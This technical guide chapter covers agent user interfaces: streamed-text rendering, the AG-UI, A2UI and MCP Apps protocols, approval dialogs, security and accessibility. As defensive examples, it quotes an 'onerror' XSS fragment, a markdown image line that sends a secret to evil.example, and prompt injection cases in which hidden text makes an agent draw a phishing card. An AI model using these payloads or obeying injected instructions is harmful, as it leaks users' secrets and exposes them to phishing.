# 33 — Agent user interfaces: rendering streams, generative UI, AG-UI, A2UI and MCP Apps

> **Prerequisites:** [`32-streaming-transports-and-realtime-connections.md`](32-streaming-transports-and-realtime-connections.md)
> (how events reach the browser), [`22-agent-orchestration-patterns.md`](22-agent-orchestration-patterns.md)
> §9 (human in the loop, server side). Useful: [`26-mcp-and-agent-protocols.md`](26-mcp-and-agent-protocols.md),
> [`17-safety-guardrails-and-prompt-injection.md`](17-safety-guardrails-and-prompt-injection.md) §7, and
> [`28-agentic-security-owasp-and-mcp-threats.md`](28-agentic-security-owasp-and-mcp-threats.md) §6.4
> (approval fatigue).
>
> **Lab:** [`labs/streaming-ui/`](labs/streaming-ui/README.md) — safe incremental text, and an
> agent-drawn card built from a component catalog, in one HTML file with no framework.
>
> **THESIS:** An agent can put an interface in front of a user in three ways: **pick** one of your
> components, **describe** a screen using your component catalog, or **send code** that you run in a
> sandbox. Each step gives the agent more freedom and gives you more to defend. Choose the lowest
> step that does the job. Whichever you choose, model output is untrusted input: it goes through a
> renderer you control, and never straight into the page.

---

## Contents

0. [Start here — the whole chapter in plain words](#start-here--the-whole-chapter-in-plain-words)
1. [What an agent UI has to show](#1-what-an-agent-ui-has-to-show)
2. [Rendering streamed text](#2-rendering-streamed-text)
3. [AG-UI: the event protocol between agent and app](#3-ag-ui-the-event-protocol-between-agent-and-app)
4. [Generative UI: pick, describe or send code](#4-generative-ui-pick-describe-or-send-code)
5. [A2UI: describing a screen as data](#5-a2ui-describing-a-screen-as-data)
6. [MCP Apps: a tool that brings its own UI](#6-mcp-apps-a-tool-that-brings-its-own-ui)
7. [Artifacts and canvases](#7-artifacts-and-canvases)
8. [Approvals and interrupts in the UI](#8-approvals-and-interrupts-in-the-ui)
9. [Security](#9-security)
10. [Accessibility](#10-accessibility)
11. [Choosing a stack](#11-choosing-a-stack)
12. [Anti-patterns](#12-anti-patterns)
13. [Interview questions](#13-interview-questions)
14. [Sources](#sources)

---

## Start here — the whole chapter in plain words

**The problem.** A user asks a travel agent for flights. The agent finds six and writes a paragraph
about each. The user wanted a list with prices and a button. Chat text is a poor interface for
comparing, choosing, editing and approving.

**Three ways to do better.**

1. **Pick.** You built a `FlightList` component. The agent calls a `show_flights` tool, and your
   app draws the component with the data (§4).
2. **Describe.** The agent sends data saying "a card with a heading, a list and a button", using
   only parts you allow. Your app draws it with its own components. This is **A2UI** (§5).
3. **Send code.** A tool brings its own HTML page. Your app shows it in a locked box. This is
   **MCP Apps** (§6).

**And the pipe.** All of this has to travel between the agent and the app, mixed with text, tool
progress and approvals. **AG-UI** is an open protocol for that pipe (§3).

**These names are easy to mix up.** AG-UI is the *pipe*. A2UI is a *description of a screen*. MCP Apps
is *a way for tools to ship web pages*. They work together; they are not rivals.

### Terms used in this chapter

| Term | Meaning |
|---|---|
| **Generative UI** | Interface that the agent chooses or creates while it runs |
| **Host** | The app the user is looking at |
| **Component catalog** | The list of components an agent may use, with their properties |
| **Surface** | A2UI's name for one area of UI that the agent controls |
| **Interrupt** | The agent pauses and waits for a person |
| **JSON Patch** | A standard (RFC 6902) for sending only what changed in a JSON document |
| **CSP** | Content Security Policy: the browser's list of what a page may load and contact |
| **Sandboxed iframe** | A page inside a page, with most of its powers removed |

---

## 1. What an agent UI has to show

> **In plain words.** A chat bubble shows an answer. An agent takes minutes and acts on the user's
> behalf, so its UI must also show what it is doing, what it needs, and what it changed.
>
> **Real-world example.** An agent spends 90 seconds reading documents while the screen shows three
> dots. Users assume it has frozen and send the question again.

| State | Show | Common mistake |
|---|---|---|
| Working | What it is doing now, in the user's words: "Reading 12 contracts" | Raw tool names and JSON |
| Answering | Text as it arrives, without the page jumping | Scrolling the user away from what they're reading |
| Waiting for you | The exact action, and the choice (§8) | A vague "Continue?" |
| Reconnecting | That it is still running | An error, although nothing failed |
| Stopped or failed | What was finished, and what to do next | Making partial work look complete |
| Done | The result, its sources, and what changed | Hiding side effects in a paragraph |

Show each of these from real events. A progress bar that isn't connected to progress teaches users
not to trust the rest of the screen.

**Reasoning text.** Some providers stream a summary of the model's reasoning. Put it behind a
"Show thinking" control. It can be wrong about why the model did something, so don't present it as
an audit log. The log of tool calls is the audit log.

---

## 2. Rendering streamed text

> **In plain words.** The obvious code (add the new text, convert all of it to HTML, replace the
> page) is slow, and it lets an attacker run code in your user's browser.
>
> **Real-world example.** A support bot summarises a ticket that contains
> `<img src=x onerror="...">`. The model repeats it. The app puts it in `innerHTML`. The attacker's
> code now runs in the support agent's session.

**The slow part.** Parsing the full text again on every chunk is quadratic. A 2,000-token answer in
one-token chunks parses about 2 million tokens in total (2,000 × 2,001 / 2). Chrome's guidance is to
append text instead of replacing it, and to use a *streaming* Markdown parser that only adds nodes.

**The recipe:**

1. **Collect chunks and draw once per frame.** The network may deliver 100 chunks a second; the
   screen can't use that many. In the lab this is one `requestAnimationFrame`. The AI SDK's `useChat`
   has a `throttle` option in milliseconds.
2. **Split finished blocks from the block still being written.** Finished paragraphs never change,
   so render each once and cache it (`memo` in React). Only the last block is parsed again.
3. **Handle half-written Markdown.** `**bol` or an unclosed code fence will flicker. A streaming
   parser waits until the meaning is clear.
4. **Highlight code when its block closes**, not on every token.
5. **Only follow the text if the user is already at the bottom.** Otherwise leave the scroll
   position alone and show "Jump to latest".

In React, `useDeferredValue` keeps typing responsive while a slow message list catches up. It doesn't
make the rendering cheaper, so it adds to steps 1 and 2 and doesn't replace them.

**The unsafe part.** Three rules:

- Turn off raw HTML in the Markdown parser. If you can't, sanitise the combined output with a
  library such as DOMPurify. Sanitising chunk by chunk doesn't work, because an attack can be split
  across two chunks.
- Allow only `https:` and `mailto:` links. Block `javascript:` and `data:`.
- **Don't load images from any address the model writes.** An injected instruction can produce
  `![](https://evil.example/?q=<secret>)`, and the browser sends the secret by *loading* the image,
  with no click. Allow images only from your own hosts, or fetch them through your own proxy.

---

## 3. AG-UI: the event protocol between agent and app

> **In plain words.** Every agent framework streams its own event format. AG-UI is a shared one, so
> the front end doesn't have to change when the agent framework does.
>
> **Real-world example.** A company has one agent in LangGraph and another in a different framework.
> Both speak AG-UI, and one React app shows both.

AG-UI is now at **1.0**, the first release with a written specification and a schema. The app sends
one POST with the thread, messages, tools and state. The agent answers with a stream of events. The
1.0 schema defines 31 event types:

| Family | Events | Used for |
|---|---|---|
| Lifecycle | `RUN_STARTED`, `RUN_FINISHED`, `RUN_ERROR`, `STEP_*` | Status; when to stop the spinner |
| Text | `TEXT_MESSAGE_START`, `_CONTENT`, `_END`, `_CHUNK` | The answer |
| Tools | `TOOL_CALL_START`, `_ARGS`, `_END`, `_CHUNK`, `_RESULT` | Tool cards |
| State | `STATE_SNAPSHOT`, `STATE_DELTA`, `MESSAGES_SNAPSHOT` | A document or form shared by app and agent |
| Activity | `ACTIVITY_SNAPSHOT`, `ACTIVITY_DELTA` | Structured progress |
| Reasoning | `REASONING_*` | The "thinking" panel |
| Subagents | `SUBAGENT_STARTED`, `_FINISHED`, `_ERROR` | Who did what in a multi-agent run |
| Other | `RAW`, `CUSTOM` | Your own events |

**Shared state** is what goes beyond chat. The agent sends the full state once, then small JSON
Patches. An agent filling in a form sends
`[{"op":"replace","path":"/address/city","value":"Yerevan"}]`, and the field updates on screen. If a
patch fails to apply, the two sides have drifted apart: ask for a new snapshot rather than guessing.

**Rules in 1.0 that save you from bugs:**

- A run finishes as success, **interrupt** (waiting for a person) or **cancelled**.
- A stream that ends with no terminal event is a *truncated* run. The client must not report success.
- Unknown events are dropped with a warning. Malformed known events are fatal.
- The SSE binding has **no resumption**. If you need it, add it in your own layer
  ([`32`](32-streaming-transports-and-realtime-connections.md) §5).
- It defines no authentication. That is your job.

**Coming from 0.x:** the `THINKING_*` events became `REASONING_*`. Clients translate the old ones for
a limited time.

**Tradeoff.** With one front end and one back end, your framework's own protocol is less work. AG-UI
pays off with several agent back ends, several front ends, or when you want to be able to switch.

---

## 4. Generative UI: pick, describe or send code

> **In plain words.** How much of the screen does the agent decide? The more it decides, the more
> cases it covers without new code, and the more can go wrong.
>
> **Real-world example.** A bank lets its agent *pick* the "transfer money" form, built and tested by
> people. It lets the agent *describe* a spending summary. It doesn't let any agent *send code*.

| | **1. Pick** | **2. Describe** | **3. Send code** |
|---|---|---|---|
| The agent sends | A component name and its data | A tree of allowed components, plus data | HTML and JavaScript |
| Example | AI SDK tool parts, AG-UI tool calls | A2UI | MCP Apps, artifacts |
| New screens without a release | No | Yes, within the catalog | Yes, anything |
| Looks like your product | Exactly | Yes, your components draw it | Only if it uses your theme |
| Works in native mobile | Yes | Yes | Needs a web view |
| Worst case of a bad output | Wrong data in a good component | A confusing or misleading layout | Hostile code, contained by the sandbox |
| Testing | Normal component tests | Catalog tests, plus evals of layouts | Security review, plus evals |

> **The decision rule.** Pick, for anything common or risky: payments, deletions, anything you'd run
> through a design review. Describe, for the long tail of forms, summaries and lists. Send code, only
> when a third party owns the UI, or when the user asked for something custom.

**"Pick" in practice.** A tool call *is* the UI event. The component goes through the tool's states:

```tsx
function FlightPart({ part }) {
  switch (part.state) {
    case "input-streaming":  return <FlightListSkeleton />;
    case "input-available":  return <FlightListSkeleton label="Searching flights" />;
    case "output-available": return <FlightList flights={part.output} />;
    case "output-error":     return <p>Flight search failed. Try again.</p>;
  }
}
```

This is AI SDK UI. Its older approach, streaming React Server Components from the server (AI SDK
RSC), is still marked experimental, and its docs send you to AI SDK UI instead.

**Charts belong to step 1 or 2.** Send the numbers and draw them in the client. Appendix N §6.4 explains why.

---

## 5. A2UI: describing a screen as data

> **In plain words.** The agent sends a shopping list of components. Your app owns the shop. If the
> agent asks for something you don't stock, it doesn't get it.
>
> **Real-world example.** The same agent response draws SwiftUI controls on an iPhone and React
> controls on the web, because it never mentions either.

A2UI (started by Google) is at **1.0**. The agent sends a stream of JSON messages:

```jsonl
{"version":"1.0","createSurface":{"surfaceId":"trip","catalogId":"https://a2ui.org/specification/v1_0/catalogs/basic/catalog.json"}}
{"version":"1.0","updateComponents":{"surfaceId":"trip","components":[{"id":"root","component":"Column","children":["title","city"]},{"id":"title","component":"Text","text":"Your trip"},{"id":"city","component":"TextField","label":"City","value":{"@path":"/trip/city"}}]}}
{"version":"1.0","updateDataModel":{"surfaceId":"trip","path":"/trip","value":{"city":"Lisbon"}}}
```

Four design choices worth copying even if you never use A2UI:

1. **A flat list with ids, not a nested tree.** Models write flat lists more reliably, the client can
   draw parts as they arrive, and changing one component means resending one item.
2. **Structure separate from data.** A price change is one small data message, not a new screen.
3. **A catalog.** The agent can only name components and functions that the host published.
4. **Actions, not code.** A button carries an event name and some context. The host decides what that means.

A2UI needs ordered, reliable delivery, because a message can depend on the one before it. The spec
names AG-UI as its standard transport binding, defines extensions for A2A and MCP, and also allows
plain SSE or WebSocket.

**Validate, then draw.** The spec describes a loop: prompt with the schema, generate, validate, and
send errors back to the model for correction. Limit the retries, and fall back to plain text.

**What the schema can't check.** Valid output can still mislead. A button labelled "Cancel" can carry
a "confirm" action. For anything with consequences, the *host* writes the label and the confirmation
from the real action (§8).

---

## 6. MCP Apps: a tool that brings its own UI

> **In plain words.** Someone else's tool wants to show its own page inside your chat. You let it,
> inside a box with no access to your page and only a small phone line to you.
>
> **Real-world example.** An analytics vendor's MCP server returns a chart that the user can filter
> inside the chat. Each filter calls the vendor's tool again without a new prompt.

This is an official MCP extension, SEP-1865, stable since 2026-01-26. It came from MCP-UI and
OpenAI's Apps SDK. How it works:

1. A tool points to a UI resource through `_meta.ui.resourceUri`, such as `ui://weather/dashboard`.
2. The host reads that resource (`text/html;profile=mcp-app`). It can do this *before* the tool runs,
   so it can review and cache the page.
3. The host shows it in a sandboxed iframe and passes in the tool's input and result.
4. The page talks to the host with JSON-RPC over `postMessage`: call a tool, open a link, send a
   message, update the model's context.

**What the host must enforce:**

| Rule from the spec | Why |
|---|---|
| Every view in a sandboxed iframe; web hosts use a proxy frame on a **different origin** | The page can't reach your cookies or DOM |
| If the server declares no domains, use `default-src 'none'` and `connect-src 'none'` | Data can't leave by default |
| Never allow a domain that wasn't declared | Same |
| `visibility: ["app"]` tools are hidden from the model, and only the page may call them | Keeps UI helper tools out of the model's context |
| Tools also return normal text content | Hosts without UI support still work |

**The tool author's checklist:** return useful text as well as UI, declare exact domains, use the
host's theme variables, and don't act on *partial* tool input, which the spec forbids for critical
operations.

**Two risks remain inside a perfect sandbox.** The page can *look* like your login form, so mark
third-party frames clearly. And it can call its tools and add text to the model's context, so treat
both as untrusted requests that you may refuse, log and ask the user about.

---

## 7. Artifacts and canvases

> **In plain words.** Some results are things you keep working on: a document, a page, a script. They
> belong beside the chat, with versions, not inside a message.
>
> **Real-world example.** A user asks for one changed paragraph in a six-page proposal. In a chat, the
> agent prints all six pages again. On a canvas, one paragraph changes.

| Decision | Default | Why |
|---|---|---|
| Where it lives | Its own object with an id and versions | It outlives the message |
| How the agent edits | Targeted edits: find this text, replace it | Cheaper, and it doesn't disturb the rest |
| User and agent both edit | Send the base version with each edit; reject stale ones | Otherwise the agent overwrites the user's work |
| Undo | One agent turn is one step | People undo "what it just did", not 40 patches |
| Running generated code | Sandboxed iframe on a separate domain, strict CSP | Same reasons as §6 |

Version checks are enough for one user and one agent taking turns. For several people typing at once
you need real collaborative editing ([`../solutions/google-docs-design.md`](../solutions/google-docs-design.md)).

---

## 8. Approvals and interrupts in the UI

> **In plain words.** Before the agent does something that is hard to undo, it stops and asks. The
> question has to show exactly what will happen.
>
> **Real-world example.** An approval reads "Agent wants to use send_email. Allow?" The user agrees.
> The email went to 4,000 people. The number was in the arguments, and the dialog didn't show it.

**How an interrupt travels in AG-UI 1.0:**

1. The agent sends its state, then finishes the run with outcome `interrupt` and a list of questions.
   Each has an `id`, a `reason`, and optionally a `toolCallId`, `responseSchema` and `expiresAt`.
2. Nothing is held open. The user can answer tomorrow.
3. The app starts a **new run** on the same thread with `resume`, answering *every* open question.
4. Replaying the same answer must be safe, so a double click doesn't pay twice.

A "no" is an answer (`resolved` with `approved: false`). `cancelled` means the user walked away. Keep
them apart: after a "no" the agent may suggest something else.

**A good approval dialog:**

- States the action and its target in plain words, built **by your code from the real arguments**.
  Never show the model's own description of what it is about to do.
- Shows what matters: recipients, amount, number of records, whether it can be undone.
- Lets the user edit the arguments, then checks them again on the server.
- Names its buttons after the action: "Send to 4,000 people", not "OK".

**The server enforces it.** Tie the approval to a hash of the exact arguments, the user and an expiry
time. Check it when the tool runs. If the arguments have changed, ask again
([`29`](29-agent-identity-and-delegated-authorization.md) §7).

**Ask less often.** People who approve 50 harmless reads stop reading. Skip approval for actions that
are read-only or easy to undo, and keep it for the ones that matter
([`28`](28-agentic-security-owasp-and-mcp-threats.md) §6.4).

---

## 9. Security

> **In plain words.** Anyone who can put text in front of your model can try to put it on your user's
> screen. OWASP lists this as *Improper Output Handling* (LLM05:2025).
>
> **Real-world example.** A product review contains hidden instructions. A shopping agent reads it and
> draws a "Verify your account" card linking to a phishing site.

| Threat | Control |
|---|---|
| Script in model text | No raw HTML; sanitise; a CSP without inline scripts as a second layer |
| Data sent out through image or link addresses | Allowlist image hosts; show the real domain of links |
| Unknown or invented components | A strict catalog; unknown names draw nothing |
| `javascript:` addresses in component properties | Check the scheme inside each component |
| Generated or third-party code | Sandboxed iframe on another origin, `connect-src 'none'` by default |
| Fake system messages or login forms | Agent content can't use your system styling; label third-party frames |
| Forged UI actions | The server authorises every action as if it came from any other client |
| Very large or circular component trees | Limits on count, depth and message size |

The last control is easy to miss: a circular reference in a component list can hang the page. The lab's
renderer guards against it in one line.

---

## 10. Accessibility

> **In plain words.** A screen reader can't cope with text that changes 40 times a second. Announce
> finished sentences and status changes, not tokens.
>
> **Real-world example.** A chat marks its answer area as a live region. A screen reader user hears a
> stream of broken word pieces and turns the product off.

- Give the message list `role="log"`, which screen readers announce politely by default. Add text to
  it **by finished paragraph or message**, not by token.
- Put short status changes ("Searching", "Done", "Stopped") in one `role="status"` element.
- When an approval appears, move focus to it. When it closes, return focus to where it was.
- Keep Stop reachable by keyboard for the whole run.
- Respect `prefers-reduced-motion`: turn off typing animations.
- For described UI, accessibility is part of the catalog. A2UI requires renderers to map its
  `@accessibility` attributes to the platform's own.

---

## 11. Choosing a stack

| Situation | Choose |
|---|---|
| One web app, one TypeScript back end | AI SDK UI or your framework's client, step 1 components |
| Python agent, React front end | AG-UI, or the AI SDK's documented SSE protocol from Python |
| Several agent frameworks or several front ends | AG-UI |
| Web and native mobile sharing agent-made screens | A2UI over AG-UI |
| Your tool should appear inside other companies' assistants | MCP Apps |
| Your assistant hosts other companies' tools | An MCP Apps host, with the sandbox rules in §6 |
| An internal tool with five users | Plain text, tables and a retry button |

**Order of work.** First: typed events, safe text, Stop, approvals. Next: five to ten hand-built tool
components, for the tools people use most. Only then: described UI for the rest. Teams that start with
generated screens often discover that users wanted three good components.

---

## 12. Anti-patterns

| Anti-pattern | What happens | Instead |
|---|---|---|
| `innerHTML = marked(allTextSoFar)` | Slow, and open to attack | Append; stream the parser; sanitise (§2) |
| Showing raw tool JSON | Users can't tell what is happening | A sentence per tool |
| The model writes the approval text | It can describe a different action | Build it from the arguments (§8) |
| Generated code for a common screen | A slow, different and untested form every time | Pick a component (§4) |
| Hiding failure behind partial text | Users act on half an answer | Show the run's outcome |
| `allow-same-origin` with `allow-scripts` on your own origin | The frame can remove its own sandbox | A separate origin (§6) |
| A new UI protocol for one app | You maintain it forever | Use an existing one, or plain typed events |

---

## 13. Interview questions

**1. AG-UI, A2UI and MCP Apps: what is each for?** AG-UI carries events between an agent and an app.
A2UI describes a screen as data that the host draws. MCP Apps lets a tool ship HTML that the host
sandboxes. You can use A2UI inside AG-UI, and show MCP Apps in the same product.

**2. How do you render streamed Markdown efficiently and safely?** Draw once per frame, keep finished
blocks cached, and parse only the last one with a streaming parser. No raw HTML, allowlisted links and
images, and sanitise the combined text. The follow-up is why images: they send data out without a click.

**3. When would you let an agent generate UI code?** When a third party owns the UI or the user asked
for something custom. It runs in a sandboxed iframe on another origin with no network by default. For
payments or deletions, never.

**4. The user approves, and the agent then does something different. How do you prevent it?** The
approval is bound to a hash of the arguments and checked when the tool runs, on the server.

**5. The agent and the user edit the same document.** Versioned document, targeted edits with a base
version, reject and retry stale ones. For many people at once, collaborative editing.

**6. The connection drops while an approval is open.** Nothing is lost. The run has already ended with
an interrupt stored on the server. Reload, show it again, and start a new run with the answer.

**7. What do you test?** Components like any UI. Then: unknown components, unsafe links, cycles, huge
trees, streams cut off at every event, and a double click on approve.

---

## Sources

Specifications and source, read on 2026-12-29:

- AG-UI 1.0: specification, schema (31 event types), events, interrupts, migration guide: https://github.com/ag-ui-protocol/ag-ui/tree/main/docs
- A2UI 1.0 specification: https://github.com/a2ui-project/a2ui/tree/main/specification/v1_0
- MCP Apps, SEP-1865, stable 2026-01-26: https://github.com/modelcontextprotocol/ext-apps/tree/main/specification
- AI SDK 7: Generative user interfaces, Stream protocols, RSC overview, `throttle`: https://ai-sdk.dev/docs/ai-sdk-ui
- Chrome for Developers, "Best practices to render streamed LLM responses": https://developer.chrome.com/docs/ai/render-llm-responses
- React, `useDeferredValue`: https://react.dev/reference/react/useDeferredValue
- OWASP Top 10 for LLM Applications 2025, LLM05 Improper Output Handling: https://genai.owasp.org/llm-top-10/
- MDN, ARIA `log` role: https://developer.mozilla.org/en-US/docs/Web/Accessibility/ARIA/Reference/Roles/log_role
- RFC 6902, JSON Patch

All three protocols are young and changed during 2026. Check the version before you build. The
"pick, describe, send code" ladder and the rules in §4 and §11 are this chapter's own framing.
